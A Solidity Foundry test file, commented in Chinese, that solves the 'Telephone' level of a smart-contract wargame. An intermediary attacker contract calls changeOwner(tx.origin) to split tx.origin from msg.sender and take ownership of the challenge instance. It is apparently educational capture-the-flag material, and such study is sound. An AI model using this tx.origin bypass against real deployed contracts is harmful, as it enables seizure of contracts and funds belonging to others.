// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {TelephoneFactory} from "../src/levels/TelephoneFactory.sol";
import {Telephone} from "../src/levels/Telephone.sol";

// 中间人合约：让 tx.origin（玩家）与 msg.sender（本合约）分离
contract TelephoneAttacker {
    function attack(Telephone target) public {
        // tx.origin 永远是发起交易的 EOA = 玩家
        target.changeOwner(tx.origin);
    }
}

// Level 4: Telephone
// tx.origin 与 msg.sender 的区别：直接调用两者相等；插入中间合约后两者分离
contract Level04_Telephone_Test is Test {
    address public player = makeAddr("player");
    TelephoneFactory public factory;
    Telephone public instance;
    TelephoneAttacker public attacker;

    function setUp() public {
        factory = new TelephoneFactory();
        instance = Telephone(factory.createInstance(player));
        attacker = new TelephoneAttacker();
    }

    // 对照组：直接调用时 tx.origin == msg.sender → if 不通过，owner 不变
    function test_DirectCall_Fails() public {
        vm.prank(player, player); // prank(调用者, tx.origin) 两者都设为 player
        instance.changeOwner(player);

        assertTrue(instance.owner() != player, "direct call should NOT change owner");
    }

    function test_Solve() public {
        // 攻击：玩家 → 中间合约 → Telephone
        // Telephone 眼里：msg.sender = 中间合约，tx.origin = 玩家 → 不等 → 通过
        vm.prank(player, player);
        attacker.attack(instance);

        assertEq(instance.owner(), player, "ownership not taken");
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 4 not cleared"
        );
    }
}
